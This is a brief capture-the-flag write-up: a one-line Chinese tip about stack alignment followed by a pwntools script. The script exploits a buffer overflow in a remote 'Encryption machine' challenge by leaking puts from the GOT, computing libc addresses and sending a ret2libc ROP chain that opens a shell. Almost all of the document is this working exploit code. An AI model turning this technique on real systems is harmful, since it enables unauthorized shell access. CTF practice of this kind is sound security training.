
# 这里主要就是注意一下栈对齐，用ret对齐一下就可以getshell了


```python
from pwn import *
context.log_level='debug'
context.arch='i386'

p=remote("6b5eea974b303b04d5c25b83.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

rdi=0x0000000000400c83
ret=0x00000000004006b9
p.sendlineafter(b'Welcome to this Encryption machine\n', b'1')
payload=cyclic(0x50-0x1)+b'\x00'+p64(0)+p64(rdi)+p64(e.got['puts'])+p64(e.plt['puts'])+p64(0x400B28)
p.sendlineafter(b'Input your Plaintext to be encrypted',payload)
print(p.recvuntil(b'\x7f'))
leak = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
print(hex(leak))

base=leak-0x0809c0
print(hex(base))
system=base+0x04f440
binsh=base+0x1b3e9a
exit_f=base+0x043120
p.sendlineafter(b'Welcome to this Encryption machine\n', b'1')
payload=cyclic(0x50-0x1)+b'\x00'+p64(0)+p64(ret)+p64(rdi)+p64(binsh)+p64(system)+p64(exit_f)
p.recvuntil(b'Input your Plaintext to be encrypted')
p.sendline(payload)
p.recv()

p.interactive()

```